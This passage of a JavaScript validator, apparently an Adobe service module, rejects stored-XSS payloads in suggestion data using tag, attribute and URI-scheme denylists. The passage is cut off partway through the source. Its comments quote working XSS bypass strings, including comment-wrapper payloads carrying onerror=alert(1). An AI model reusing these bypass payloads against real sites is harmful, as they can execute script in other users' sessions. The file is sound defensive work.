/*
 * Copyright 2026 Adobe. All rights reserved.
 * This file is licensed to you under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License. You may obtain a copy
 * of the License at http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software distributed under
 * the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR REPRESENTATIONS
 * OF ANY KIND, either express or implied. See the License for the specific language
 * governing permissions and limitations under the License.
 */

/**
 * @fileoverview Content validation for caller-supplied suggestion `data`
 * (VULN-37518).
 *
 * Several `data` fields are rendered as markdown/HTML in the UI, so an
 * authenticated tenant could previously store an active payload
 * (`<iframe srcdoc="<script>…">`, `[x](javascript:…)`, a HAST node carrying an
 * `onerror` property) that later executes in another user's session.
 *
 * Two deliberate design choices:
 *
 *  1. **Everything is checked; exemptions are explicit.** The set of rendered
 *     fields is large and grows with every opportunity type (see
 *     `normalizeChangeEvidence` in `src/support/edge-deployment-events.js`), and
 *     `ALLOWED_I18N_FIELDS` (`src/dto/suggestion.js`) promotes nested
 *     `data.i18n.<locale>.*` values into that same render path. An inclusion
 *     list would drift and would miss the i18n nesting entirely, so the walk
 *     covers the whole object and `EXEMPT_FIELDS` carves out the few fields that
 *     legitimately quote the customer's own (possibly hostile) markup.
 *
 *  2. **Executable constructs are rejected, ordinary HTML is not.** Fields such
 *     as `semanticHtml`, `patchValue` and `expectedContentAfter` are HTML
 *     patches by design and are deployed to the edge, so a blanket "no HTML"
 *     rule would break autofix. No legitimate suggestion — prose, markdown or
 *     patch — ever needs a script, an inline event handler or a `javascript:`
 *     URI.
 *
 * We reject rather than strip: silently rewriting an autofix patch would ship
 * corrupted HTML to a customer's live site; a 400 is honest.
 *
 * NOTE: this is a denylist, like `sanitizeMarkdown` in
 * `src/support/feedback-redaction.js`, and denylists are inherently leaky
 * (mutation-XSS and novel-vector variants). It is defence in depth — render-time
 * sanitization in the UI remains the primary control.
 */

import { isObject } from '@adobe-aem-sites/spacecat-shared-utils';

/**
 * Elements that can execute script, load foreign content, or re-target the
 * document. Matched on the tag name of any parsed tag and on a HAST `tagName`.
 * @type {Set<string>}
 */
const UNSAFE_TAGS = new Set([
  'script', 'iframe', 'frame', 'frameset', 'object', 'embed', 'svg', 'math',
  'base', 'style', 'template', 'form', 'noscript',
]);

/**
 * Elements from `UNSAFE_TAGS` that load or execute nothing when they carry no
 * attributes at all, so an attributeless one is inert. They collide with
 * ordinary prose — generic-type notation ("change the return type to
 * `Promise<Object>`", "a `List<Frame>`") and UI copy ("wrap the inputs in a
 * `<form>`") — and the tag scan inspects their fallback/child content on its own
 * pass regardless. Any attribute at all puts the element back on the list.
 *
 * `script` and `style` are deliberately absent: both are dangerous precisely
 * because of their *body*, not their attributes. So are `svg`, `math` and
 * `template`, whose content is reparsed in a foreign/inert context and is the
 * basis of the mutation-XSS smuggling vectors.
 * @type {Set<string>}
 */
const INERT_WITHOUT_ATTRIBUTES = new Set(['object', 'embed', 'form', 'frame', 'frameset', 'base']);

/**
 * Attribute names that are dangerous regardless of their value. Matched after
 * lowercasing, so both the HTML spelling (`xlink:href`) and the HAST property
 * spelling (`xLinkHref`) are listed in their lowercased forms.
 * @type {Set<string>}
 */
const UNSAFE_ATTRIBUTES = new Set(['srcdoc', 'formaction', 'xlink:href', 'xlinkhref']);

/**
 * Attribute / property names whose value a browser resolves as a URL. A value
 * under one of these is checked for a script-bearing scheme even when it
 * contains whitespace, because `href="javascript: alert(1)"` executes.
 * @type {Set<string>}
 */
const URL_VALUED_KEYS = new Set([
  'href', 'src', 'srcset', 'action', 'formaction', 'data', 'poster', 'background',
  'cite', 'codebase', 'longdesc', 'manifest', 'profile', 'usemap', 'ping',
  'xlink:href', 'xlinkhref', 'url', 'uri', 'link', 'baseurl', 'imageurl', 'targeturl',
]);

/**
 * Fields whose string value is skipped. These quote the customer's own page or
 * source for diagnostic display and may legitimately contain a `<script>` tag;
 * they are not treated as trusted markup by the UI. Keep this list short —
 * adding to it is a deliberate, reviewable act.
 *
 * `patchContent` is a unified git diff of the customer's source (CWV and other
 * code-patch opportunities). It is shown as escaped text (`CodeDiffViewer`
 * renders it inside a `<pre>`), downloaded as a `.diff`, and applied by the
 * autofix worker as a git patch; it is never rendered or deployed as HTML.
 * Even an untouched `head.html` diff carries `<script src=…>` context lines, so
 * scanning it rejected every such CWV patch (SITES-54654).
 * @type {Set<string>}
 */
export const EXEMPT_FIELDS = new Set(['diffContent', 'patchContent']);

/**
 * Fields that hold an array of captured page fragments rather than a single
 * string. The accessibility audits populate `htmlWithIssues` as
 * `[{ targetSelector, updateFrom }]`, where `updateFrom` is the customer's own
 * failing element — frequently the very markup on the denylist, since rules such
 * as `frame-title`, `svg-img-alt` and `object-alt` exist to report exactly those
 * elements. Only the captured-source leaves are exempt; anything else in the
 * subtree (a generated `updateTo`, a HAST node) is still validated.
 * @type {Set<string>}
 */
export const CAPTURED_SOURCE_FIELDS = new Set(['htmlWithIssues']);

/**
 * Leaf keys inside a captured-source subtree that hold the customer's markup.
 * @type {Set<string>}
 */
const CAPTURED_SOURCE_LEAVES = new Set([
  'updateFrom', 'update_from', 'targetSelector', 'target_selector',
]);

/**
 * Traversal bounds. Suggestion `data` can carry large edge patches and deep HAST
 * trees, so the walk is bounded to keep the validator from becoming the DoS it
 * is meant to prevent. Chosen well above any legitimate payload observed.
 *
 * A payload over a bound is reported as a limit error, not a content violation,
 * and the caller gets a 413. Known limitation: a *stored* row that already
 * exceeds one of these bounds cannot be PATCHed at all, because the limit is
 * reached before the carve-out for unchanged stored content can apply. No such
 * row has been observed, and the ceilings are far above the largest payload in
 * the corpus; if one turns up, the fix is to raise the bound rather than to skip
 * validation for it.
 */
const MAX_DEPTH = 100;
const MAX_NODES = 50000;
const MAX_SCANNED_CHARS = 5000000;

/**
 * Control characters browsers ignore inside markup and URIs. Tab, LF, CR and
 * form feed are kept: all four are HTML whitespace, so deleting them would glue
 * two attributes into one and hide `<img src=x{FF}onerror=...>` from the scan.
 */
// eslint-disable-next-line no-control-regex -- matching control characters is the point
const CONTROL_CHARS = /[\u0000-\u0008\u000B\u000E-\u001F\u007F]/g;

/** Named entities worth decoding for detection purposes. */
const NAMED_ENTITIES = {
  lt: '<',
  gt: '>',
  amp: '&',
  quot: '"',
  apos: "'",
  colon: ':',
  sol: '/',
  tab: '\t',
  newline: '\n',
  nbsp: ' ',
};

const ENTITY_RE = /&(#x[0-9a-f]+|#[0-9]+|[a-z]+);?/gi;

/**
 * The *opening* of a tag only: `<` or `</` immediately followed by a name. No
 * whitespace is allowed after `<` because a browser does not start a tag there
 * (`< p>` is text), and the attribute body is deliberately NOT captured here —
 * deciding where a tag ends is `parseAttributes`' job, because a regex cannot do
 * it the way the HTML tokenizer does. See the note on `parseAttributes`.
 */
const TAG_OPEN_RE = /<(\/?)([a-z][a-z0-9:-]*)/g;

/**
 * The same opening, used only to find where the next one starts. Global so the
 * search can be anchored with `lastIndex`; every call sets `lastIndex` first, so
 * no state carries between calls.
 */
const NESTED_TAG_OPEN_RE = /<\/?[a-z]/g;

/**
 * Index of the next tag opening at or after `from`, or -1.
 *
 * @param {string} source
 * @param {number} from
 * @returns {number}
 */
function findNextTagOpen(source, from) {
  NESTED_TAG_OPEN_RE.lastIndex = from;
  const match = NESTED_TAG_OPEN_RE.exec(source);
  return match === null ? -1 : match.index;
}

/**
 * Index of the first `needle` at or after `from`, memoised so that a run of
 * overlapping queries stays linear.
 *
 * `indexOf` is monotone in its start index, so a cached hit that still sits
 * ahead of `from` is the answer, and a cached miss (`Infinity`) is a miss for
 * every later start too. Only a hit that has fallen behind `from` forces a fresh
 * search, and those searches start where the last one ended, so they are
 * disjoint.
 *
 * @param {object} memo - the per-scan memo bag
 * @param {string} key - the field in that bag to use, initialised to -1
 * @param {string} source
 * @param {string} needle
 * @param {number} from
 * @returns {number} the index, or `Infinity` when the needle does not occur
 */
function indexOfMemo(memo, key, source, needle, from) {
  if (memo[key] < from) {
    const at = source.indexOf(needle, from);
    // eslint-disable-next-line no-param-reassign -- memo is an intentional accumulator
    memo[key] = at === -1 ? Infinity : at;
  }
  return memo[key];
}

/** HTML whitespace — the characters that separate attributes. */
const ATTR_WS = ' \t\n\r\f';

/** An event handler used as an attribute name or a HAST `properties` key. */
const EVENT_HANDLER_KEY_RE = /^on[a-z0-9_-]+$/;

/**
 * Characters allowed in a key echoed back in an error message. Error messages
 * reach the client through `badRequest()`, which copies them verbatim into the
 * `x-error` response header, so an attacker-controlled key must never be able to
 * carry CR/LF or other header-breaking bytes.
 */
const UNSAFE_KEY_CHARS = /[^A-Za-z0-9_.:[\]-]/g;
const MAX_KEY_LENGTH = 48;
const MAX_PATH_LENGTH = 120;
const MAX_MESSAGE_LENGTH = 300;

/**
 * Prefix on messages that report a traversal limit rather than a content
 * violation. A payload too big to check is an operational signal, not an
 * attempted attack, and the two must be distinguishable in the logs.
 */
const LIMIT_PREFIX = 'payload not validated: ';

/**
 * Script-bearing URI schemes, anchored to the start of a candidate URI. Only
 * ever applied to something that is actually in URI position (see
 * `findUriViolation`) — run over whole prose leaves it rejects ordinary text
 * such as "JavaScript: The Definitive Guide".
 */
const UNSAFE_URI_RE = /^(?:javascript|vbscript)\s*:|^data\s*:\s*(?:text\/html|text\/xml|image\/svg|application\/)/;

/**
 * A markdown inline target `](…)` or reference definition `]: …`.
 *
 * The leading noise is one character class rather than the `\s*<?\s*` it reads
 * as, because two adjacent quantifiers that can both match the same character
 * are quadratic: `](` followed by n spaces and a `)` makes the engine try every
 * split of those spaces before failing. A single class has one way to match a
 * run, so the scan stays linear. It also catches `](<<javascript:…>)`, which the
 * single optional `<` walked past.
 */
const MARKDOWN_TARGET_RE = /\]\s*[(:][\s<]*([^\s)>]+)/g;

/** A CSS `url(…)` target. One class for the same reason as above. */
const CSS_URL_RE = /url\s*\([\s'"]*([^)'"]+)/g;

/** Characters a browser drops while resolving a URL. */
const URI_IGNORED_WS = /[\t\n\r\f]/g;

/**
 * Render an object key for inclusion in an error message. Keys are caller
 * controlled, and the message is echoed in the `x-error` header, so anything
 * outside a conservative charset is replaced and the result is length-capped.
 *
 * @param {string} key
 * @returns {string}
 */
function safeKey(key) {
  const cleaned = key.replace(UNSAFE_KEY_CHARS, '_');
  return cleaned.length > MAX_KEY_LENGTH ? `${cleaned.slice(0, MAX_KEY_LENGTH)}...` : cleaned;
}

/**
 * Cap a path for display, keeping the tail — the leaf is the useful part. Done
 * at the path rather than at the whole message so the reason is never truncated
 * away.
 *
 * @param {string} path
 * @returns {string}
 */
function shortPath(path) {
  return path.length > MAX_PATH_LENGTH ? `...${path.slice(-MAX_PATH_LENGTH)}` : path;
}

/**
 * Decode HTML entities one pass. Detection-only: the result is never persisted,
 * so a missing trailing semicolon is treated as decodable (browsers are lenient
 * and attackers rely on it).
 *
 * @param {string} value
 * @returns {string}
 */
function decodeEntitiesOnce(value) {
  return value.replace(ENTITY_RE, (match, body) => {
    if (body[0] === '#') {
      const codePoint = body[1] === 'x' || body[1] === 'X'
        ? Number.parseInt(body.slice(2), 16)
        : Number.parseInt(body.slice(1), 10);
      if (!Number.isFinite(codePoint) || codePoint < 0 || codePoint > 0x10FFFF) {
        return match;
      }
      // Safe: the pattern guarantees at least one digit and the range is checked
      // above, so fromCodePoint cannot throw here.
      return String.fromCodePoint(codePoint);
    }
    const named = NAMED_ENTITIES[body.toLowerCase()];
    return named === undefined ? match : named;
  });
}

/**
 * Strip ignorable control characters and lowercase. No entity decoding: this is
 * the form a renderer actually sees.
 *
 * @param {string} value
 * @returns {string}
 */
function stripControls(value) {
  return value.replace(CONTROL_CHARS, '').toLowerCase();
}

/**
 * Normalise a string for detection: strip ignorable control characters, decode
 * entities until stable (bounded, so a decoding bomb can't spin), lowercase.
 *
 * @param {string} value
 * @returns {string}
 */
function normalize(value) {
  let out = value.replace(CONTROL_CHARS, '');
  for (let i = 0; i < 3; i += 1) {
    const decoded = decodeEntitiesOnce(out).replace(CONTROL_CHARS, '');
    if (decoded === out) {
      break;
    }
    out = decoded;
  }
  return out.toLowerCase();
}

/**
 * Scan a tag's attributes the way the HTML tokenizer does, starting just past
 * the tag name, and report where the tag ends.
 *
 * Deciding where a tag ends is done here, by scanning, rather than in a regex,
 * because a regex gets wrong exactly the cases that matter:
 *
 *  - A closing quote starts the next attribute: `<img src="x"onerror=1>` is two
 *    attributes, not one.
 *  - Text inside a quoted value is never an attribute name:
 *    `<p title="only=yes">` is one attribute, not a handler.
 *  - A quote is only special right after `=`. Anywhere else it is a parse error
 *    that the tokenizer *keeps as a literal character*, so `<img src=x"
 *    onerror=1>` is an unquoted value `x"` followed by a live `onerror`, and
 *    `<img a"b onerror=1>` is an attribute literally named `a"b` followed by a
 *    live `onerror`. A quote-aware regex treats the stray quote as opening a
 *    value, runs to the end of the string looking for its partner, and walks
 *    straight past the handler.
 *
 * Single pass, so linear in the tag length.
 *
 * `limit` is where the scan stops, treated as the end of the string. Its only
 * caller passes the next tag opening, so that nothing is read through a quoted
 * value. See `scanTags`.
 *
 * @param {string} source - the full string being scanned
 * @param {number} start - index just past the tag name
 * @param {number} limit - index to stop at, treated as the end of the string
 * @returns {{ attributes: Array<{ name: string, value: string }>, end: number }}
 *   the parsed attributes and the index just past the tag's `>` (or `limit` for
 *   a tag truncated by the limit or by the end of the string)
 */
function parseAttributes(source, start, limit) {
  const attributes = [];
  let i = start;
  while (i < limit) {
    while (i < limit && (ATTR_WS.includes(source[i]) || source[i] === '/')) {
      i += 1;
    }
    if (i >= limit || source[i] === '>') {
      break;
    }
    if (source[i] === '=') {
      // A stray `=` before any name starts no attribute.
      i += 1;
      // eslint-disable-next-line no-continue -- nothing to record for a stray '='
      continue;
    }
    const nameStart = i;
    while (
      i < limit
      && !ATTR_WS.includes(source[i])
      && source[i] !== '='
      && source[i] !== '/'
      && source[i] !== '>'
    ) {
      i += 1;
    }
    const name = source.slice(nameStart, i);
    const afterName = i;
    while (i < limit && ATTR_WS.includes(source[i])) {
      i += 1;
    }
    if (i >= limit || source[i] !== '=') {
      attributes.push({ name, value: '' });
      i = afterName;
      // eslint-disable-next-line no-continue -- valueless attribute
      continue;
    }
    i += 1;
    while (i < limit && ATTR_WS.includes(source[i])) {
      i += 1;
    }
    const quote = source[i];
    let value;
    if (quote === '"' || quote === "'") {
      i += 1;
      const valueStart = i;
      while (i < limit && source[i] !== quote) {
        i += 1;
      }
      value = source.slice(valueStart, i);
      // Step past the closing quote. An unterminated value runs to the limit,
      // which is what the tokenizer does at the end of the string too.
      i += 1;
    } else {
      const valueStart = i;
      while (i < limit && !ATTR_WS.includes(source[i]) && source[i] !== '>') {
        i += 1;
      }
      value = source.slice(valueStart, i);
    }
    attributes.push({ name, value });
  }
  return { attributes, end: i < limit ? i + 1 : limit };
}

/**
 * Decide whether a candidate URI carries a script-bearing scheme.
 *
 * @param {string} candidate - an already entity-decoded, lowercased value
 * @returns {boolean}
 */
function hasUnsafeScheme(candidate) {
  return UNSAFE_URI_RE.test(candidate.replace(URI_IGNORED_WS, '').trimStart());
}

/**
 * Look for a script-bearing URI scheme, but only where a browser would actually
 * resolve the value as a URL:
 *
 *  - the leaf's own key names a URL-valued property (`href`, `src`, `url`, …);
 *  - the whole value is a single whitespace-free token, i.e. the field holds a
 *    bare URI;
 *  - a markdown link/image target `](…)` or reference definition `]: …`;
 *  - a CSS `url(…)` target.
 *
 * Attribute values are covered separately, by `findTagViolation` for an
 * attribute parsed on a tag and by `findAttributeTokenViolation` for one found
 * as a bare `name=value` token.
 *
 * Anchoring matters: an unanchored scan over prose rejects "JavaScript: The
 * Definitive Guide" and "replace javascript: links with buttons", neither of
 * which is a sink — GFM autolinking only ever promotes http/https/ftp/mailto.
 *
 * @param {string} decoded - the entity-decoded, lowercased value
 * @param {string|null} leafKey - the object key this value sits under, if any
 * @returns {boolean}
 */
function findUriViolation(decoded, leafKey) {
  const keyIsUrlValued = leafKey !== null && URL_VALUED_KEYS.has(leafKey.toLowerCase());
  const isBareToken = !/\s/.test(decoded.trim()) && decoded.trim().length > 0;
  if ((keyIsUrlValued || isBareToken) && hasUnsafeScheme(decoded)) {
    return true;
  }

  for (const re of [MARKDOWN_TARGET_RE, CSS_URL_RE]) {
    re.lastIndex = 0;
    let match = re.exec(decoded);
    while (match !== null) {
      if (hasUnsafeScheme(match[1])) {
        return true;
      }
      match = re.exec(decoded);
    }
  }

  return false;
}

/**
 * Collapse an attribute or HAST property name to a single comparable form. The
 * HTML spelling and the HAST camelCase spelling of the same thing differ only
 * by case and separators — `http-equiv`/`httpEquiv`, `xlink:href`/`xLinkHref` —
 * so stripping `-` and `:` after lowercasing lets one rule set cover both.
 *
 * @param {string} name
 * @returns {string}
 */
function normalizeAttributeName(name) {
  return name.toLowerCase().replace(/[-:]/g, '');
}

/**
 * The rules that condemn an attribute on its own, independent of the element it
 * sits on. Returned as a sentence fragment so both callers can frame it: the tag
 * scan names the element it found the attribute on, the token scan cannot.
 *
 * @param {string} name - already lowercased
 * @param {string} value
 * @returns {string|null} the fragment, or null
 */
function findAttributeViolation(name, value) {
  if (EVENT_HANDLER_KEY_RE.test(name)) {
    return `an inline event handler ("${safeKey(name)}")`;
  }
  if (UNSAFE_ATTRIBUTES.has(name) || UNSAFE_ATTRIBUTES.has(normalizeAttributeName(name))) {
    return `a disallowed "${safeKey(name)}" attribute`;
  }
  // Every attribute value is a URI position candidate: a browser resolves
  // `href`/`src`/`action`/… as URLs, and an unknown attribute costs nothing to
  // check because the match is anchored at the start of the value.
  if (value !== '' && hasUnsafeScheme(normalize(value))) {
    return `a disallowed URI scheme in the "${safeKey(name)}" attribute`;
  }
  return null;
}

/**
 * Element-level rules that turn on the presence of a particular attribute.
 * Shared by the raw-string tag scan and the HAST node check so a construct
 * caught in serialised markup is also caught in the tree form of the same thing.
 *
 * @param {string} tagName - already lowercased
 * @param {Array<{ name: string, value: string }>} attributes
 * @returns {string|null} reason, or null
 */
function findElementRuleViolation(tagName, attributes) {
  // `<meta http-equiv=refresh>` re-targets the document; `<link rel=import>`
  // pulls in a foreign document. A description or canonical tag does neither.
  if (tagName === 'meta' && attributes.some((a) => normalizeAttributeName(a.name) === 'httpequiv')) {
    return 'contains a disallowed <meta http-equiv> element';
  }
  if (tagName === 'link' && attributes.some(
    (a) => normalizeAttributeName(a.name) === 'rel' && String(a.value).toLowerCase().includes('import'),
  )) {
    return 'contains a disallowed <link rel="import"> element';
  }
  return null;
}

/**
 * Decide whether an opening tag is allowed.
 *
 * `meta`, `link` and JSON-LD `script` are not blocked outright: they are the
 * literal output of the `meta-tags`, `canonical` and `structured-data` autofixes,
 * so a blanket rule would 400 every one of those suggestions. Each is narrowed
 * to the construct that is actually dangerous instead.
 *
 * @param {string} tagName
 * @param {Array<{ name: string, value: string }>} attributes
 * @param {string} source - the full normalised string, for reading a tag body
 * @param {number} bodyStart - index just past this tag
 * @param {object} scriptScan - per-scan memo bag keeping repeated `<script`
 *   openings linear
 * @returns {string|null} the violation, or null
 */
function findTagViolation(tagName, attributes, source, bodyStart, scriptScan) {
  if (tagName === 'script') {
    // The media type may carry parameters (`application/ld+json; charset=utf-8`).
    const type = attributes.find((a) => a.name === 'type')?.value.split(';')[0].trim();
    if (type !== 'application/ld+json') {
      return 'contains a disallowed <script> element';
    }
    // A JSON-LD body is NOT stepped over. A browser does hand it to a JSON
    // parser rather than to the HTML parser, so markup inside a JSON string
    // value is genuinely inert — but acting on that requires knowing the
    // element exists in the browser's parse, and every attempt to decide that
    // from the text alone has been bypassed by a shape it did not model (a
    // comment wrapper, an RCDATA wrapper, a quoted attribute value, a bogus
    // comment). The body is scanned as markup instead. Benign markup inside a
    // JSON string (`{"description":"Visit <b>our shop</b>"}`) passes the
    // denylist on its own merits, so the skip was buying very little.
    const bodyEnd = indexOfMemo(scriptScan, 'closeAt', source, '</script', bodyStart);
    // An unterminated block swallows whatever follows it.
    if (bodyEnd === Infinity) {
      return 'contains a <script> element that is never closed';
    }
    // `<!--` is the one sequence that escapes script-data state: it puts the
    // tokenizer into script-data-escaped, where a following `</script>` no
    // longer closes the block and the rest of the document is swallowed.
    if (indexOfMemo(scriptScan, 'commentAt', source, '<!--', bodyStart) < bodyEnd) {
      return 'contains a <script> element whose JSON-LD body opens an HTML comment';
    }
    return null;
  }

  if (UNSAFE_TAGS.has(tagName)) {
    if (INERT_WITHOUT_ATTRIBUTES.has(tagName) && attributes.length === 0) {
      return null;
    }
    return `contains a disallowed <${tagName}> element`;
  }

  // `<meta http-equiv=refresh>` re-targets the document; `<link rel=import>`
  // pulls in a foreign document. A description or canonical tag does neither.
  const elementRule = findElementRuleViolation(tagName, attributes);
  if (elementRule !== null) {
    return elementRule;
  }

  for (const { name, value } of attributes) {
    const fragment = findAttributeViolation(name, value);
    if (fragment !== null) {
      return `contains ${fragment} on <${tagName}>`;
    }
  }

  return null;
}

/**
 * Scan a string for tag openings, reading it as if no tag were already open.
 *
 * Every `<name` is its own opening and attribute parsing stops at the next one,
 * so nothing is read through a quoted value. That is deliberately not how a
 * browser reads a tag — it is how a browser reads the *text* that an HTML
 * comment, an RCDATA element or a markdown code span leaves behind, which is the
 * context a quoted value cannot be trusted in. Attributes a browser would see on
 * the other reading are covered by `findAttributeTokenViolation`, which needs no
 * reading at all.
 *
 * Linear: a tag's parse span ends at the next opening, which is at or before the
 * next span's start, so the spans are disjoint.
 *
 * @param {string} source - the normalised string
 * @returns {string|null} the first violation found, or null
 */
function scanTags(source) {
  const scriptScan = { closeAt: -1, commentAt: -1 };
  TAG_OPEN_RE.lastIndex = 0;
  let match = TAG_OPEN_RE.exec(source);
  while (match !== null) {
    const [, closing, tagName] = match;
    const afterTagName = TAG_OPEN_RE.lastIndex;
    const nextAt = findNextTagOpen(source, afterTagName);
    const limit = nextAt === -1 ? source.length : nextAt;
    const { attributes, end } = parseAttributes(source, afterTagName, limit);
    if (closing === '') {
      const reason = findTagViolation(tagName, attributes, source, end, scriptScan);
      if (reason !== null) {
        return reason;
      }
    }
    // `end` is never behind `afterTagName`, which is itself past this match, so
    // the scan always advances.
    TAG_OPEN_RE.lastIndex = Math.max(end, afterTagName);
    match = TAG_OPEN_RE.exec(source);
  }
  return null;
}

/**
 * Characters that end an attribute name. Everything else is part of one, which
 * is close to the HTML rule and deliberately wider than `[a-z-]` so that a name
 * is never split into a shorter, innocuous-looking one.
 */
const ATTR_NAME_STOP = ' \t\n\r\f"\'<>/=';

/**
 * Scan a string for attribute-like `name=value` tokens, wherever they appear.
 *
 * This is the answer to a question five rounds of review have settled: which
 * element an attribute belongs to cannot be recovered from a string that carries
 * no parse context, and every model that guessed has been bypassed by a shape it
 * did not predict. The last of those bypasses needed only two ingredients that
 * defeat opposite guesses at once —
 *
 *     <!-- <p title=" --> <img title="<b>" onerror=alert(1)> <b c=" -->
 *
 * a comment wrapper, so a tag-aware reading sees one long quoted value and never
 * reaches `onerror`; and a `<` inside the live tag's own quoted value, so a
 * reading that stops at the next `<` never reaches it either.
 *
 * So this scan guesses nothing — not even about quoting. It anchors on *every*
 * `=` in the string, takes the name immediately before it and the value
 * immediately after, and applies the attribute rules to every such pair, whether
 * or not any tag appears to be open. An attribute a browser could act on is a
 * `name=value` pair somewhere in the string, so it is in this enumeration under
 * every reading.
 *
 * "Every `=`" is the load-bearing word, and the sixth bypass was earned by
 * weakening it. An earlier form of this scan advanced the cursor past a quoted
 * value, which made the enumeration depend on a running left-to-right quote
 * pairing — the one piece of global state left in it. One stray quote at a value
 * position flips the parity of every quote after it, so the live tag's *opening*
 * quote is consumed as some earlier token's *closing* quote, and the live tag's
 * closing quote then opens a span that swallows the handler:
 *
 *     <!-- z=" --> <img src=x title="<b x=" onerror=alert(1)> <i y=" -->
 *
 * Here `z="` closed on the `title="` quote and `x="` closed on the `y="` quote,
 * so `onerror=` fell inside a span and was never anchored on, while a browser
 * reads `onerror` as a live attribute. A value span no longer moves the cursor,
 * so there is no parity to flip: the `=` of `onerror` is visited like any other.
 *
 * The cost is over-approximation, now also inside quoted values: text that merely
 * looks like an attribute is judged as one, so `<img src=x "onerror=1>` and
 * `<p title="onclick=f()">` are both rejected even though a browser fires
 * neither. Telling those apart from the live `<img src="x"onerror=1>` needs
 * exactly the parse state this scan exists to do without, and rejecting all of
 * them is the safe side of the trade. It is reached only for a string that
 * already contains a raw `<`.
 *
 * Linear, and each clause is needed for it:
 *
 *  - The backward name walk stops at the first stop character, and `=` is one, so
 *    a run of name characters is walked in full only by the first `=` after it.
 *  - A quoted value ends at the first quote after its own opening quote. Distinct
 *    `=` have distinct opening quotes, so those spans cannot overlap and their
 *    lengths telescope.
 *  - An unquoted value stops at `=` as well as at whitespace and `>`, so those
 *    reads are disjoint too. Without that stop, `'='.repeat(n) + 'a'.repeat(n)`
 *    would read the same tail once per `=`. Truncating at `=` cannot hide
 *    anything: the scheme match is anchored at the start of the value, and an
 *    unquoted `rel=import` contains no `=`.
 *  - The search for a closing quote is memoised, so a missing one is searched for
 *    once. That stays correct because the memo is only ever consulted with a
 *    non-decreasing start: the first non-whitespace after one `=` is at or before
 *    the next `=`.
 *
 * @param {string} source - the normalised string
 * @returns {string|null} the first violation found, or null
 */
function findAttributeTokenViolation(source) {
  const quoteScan = { '"': -1, "'": -1 };
  let at = source.indexOf('=');
  while (at !== -1) {
    let nameEnd = at;
    while (nameEnd > 0 && ATTR_WS.includes(source[nameEnd - 1])) {
      nameEnd -= 1;
    }
    let nameStart = nameEnd;
    while (nameStart > 0 && !ATTR_NAME_STOP.includes(source[nameStart - 1])) {
      nameStart -= 1;
    }
    const name = source.slice(nameStart, nameEnd);

    let i = at + 1;
    while (i < source.length && ATTR_WS.includes(source[i])) {
      i += 1;
    }
    const quote = source[i];
    let value;
    if (quote === '"' || quote === "'") {
      const close = indexOfMemo(quoteScan, quote, source, quote, i + 1);
      if (close !== Infinity) {
        value = source.slice(i + 1, close);
      }
    }
    if (value === undefined) {
      // Either unquoted, or a quote with nothing closing it.
      const valueStart = i;
      while (i < source.length && !ATTR_WS.includes(source[i])
        && source[i] !== '>' && source[i] !== '=') {
        i += 1;
      }
      value = source.slice(valueStart, i);
    }

    if (name !== '') {
      const fragment = findAttributeViolation(name, value);
      if (fragment !== null) {
        return `contains ${fragment}`;
      }
      // The element rules, reduced to the part that survives without knowing the
      // element (see `findElementRuleViolation`). `http-equiv` is meaningful only
      // on `<meta>` and `rel="import"` only on `<link>`, so treating either as
      // condemning on its own over-approximates to elements where it is inert —
      // and neither has a benign use anywhere in suggestion data.
      if (normalizeAttributeName(name) === 'httpequiv') {
        return 'contains a disallowed "http-equiv" attribute';
      }
      if (name === 'rel' && value.includes('import')) {
        return 'contains a disallowed rel="import" attribute';
      }
    }

    // Deliberately `at + 1`, never past the value: see the parity note above.
    at = source.indexOf('=', at + 1);
  }
  return null;
}

/**
 * Inspect a single string leaf.
 *
 * @param {string} value
 * @param {string|null} leafKey - the object key this value sits under, if any
 * @returns {string|null} reason, or null when the value is clean
 */
function findStringViolation(value, leafKey) {
  if (value.length === 0) {
    return null;
  }

  // URI schemes are checked against the entity-decoded form: an href is decoded
  // by the parser before the URL is used, so `java&#9;script:` is live.
  if (findUriViolation(normalize(value), leafKey)) {
    return 'contains a disallowed URI scheme (javascript:, vbscript: or data:)';
  }

  // Tags are checked against the raw form only. `&lt;script&gt;` renders as
  // visible text, never as an element, so decoding before the tag scan would
  // reject ordinary prose that quotes markup ("remove the &lt;script&gt; tag").
  const raw = stripControls(value);
  if (!raw.includes('<')) {
    return null;
  }

  // Two scans, because they answer different questions. The tag scan decides
  // which *elements* are present, reading the string as the text a wrapper
  // leaves behind. The token scan decides which *attributes* are present, and
  // reads nothing into the string at all — which is what makes it immune to the
  // wrapper compositions that defeat any particular reading. See `scanTags` and
  // `findAttributeTokenViolation`.
  return scanTags(raw) ?? findAttributeTokenViolation(raw);
}

/**
 * True when the value looks like a HAST element node, i.e. its `properties` bag
 * holds HTML attributes rather than arbitrary application data. Ordinary
 * application data that happens to carry a `tagName` string (`{ tagName:
 * 'form' }`) is not HAST and is not treated as markup.
 *
 * @param {object} value
 * @returns {boolean}
 */
function isHastElement(value) {
  if (typeof value.tagName !== 'string') {
    return false;
  }
  return value.type === 'element'
    || isObject(value.properties)
    || Array.isArray(value.children);
}

/**
 * Compare a HAST property value against its stored counterpart. Property values
 * are primitives or flat arrays of primitives (`className: ['a', 'b']`), so a
 * shallow comparison is exact here and stays O(n) — it is only ever reached for
 * a key that already matched by name.
 *
 * @param {*} value
 * @param {*} previous
 * @returns {boolean} true when the value was carried over untouched
 */
function isUnchangedPropertyValue(value, previous) {
  if (Array.isArray(value)) {
    return Array.isArray(previous)
      && value.length === previous.length
      && value.every((item, i) => item === previous.at(i));
  }
  return value === previous;
}

/**
 * Compare a whole HAST `properties` bag against its stored counterpart.
 *
 * @param {object} properties
 * @param {*} previousProperties
 * @returns {boolean} true when every key and value was carried over untouched
 */
function isUnchangedPropertiesBag(properties, previousProperties) {
  if (!isObject(previousProperties)) {
    return false;
  }
  const keys = Object.keys(properties);
  return keys.length === Object.keys(previousProperties).length
    && keys.every((key) => Object.hasOwn(previousProperties, key)
      && isUnchangedPropertyValue(properties[key], previousProperties[key]));
}

/**
 * Inspect the keys of a HAST `properties` bag. Key checks are applied only here,
 * never to ordinary object keys, so application fields such as `onboarding` are
 * not mistaken for event handlers.
 *
 * @param {object} properties
 * @param {string} path
 * @param {object} [previousProperties] - the same bag in the stored payload
 * @returns {string|null} error message, or null
 */
function findPropertyKeyViolation(properties, path, previousProperties) {
  for (const key of Object.keys(properties)) {
    // A property carried over from the stored payload was not written by this
    // request — but only if its VALUE is unchanged too. Skipping on the key
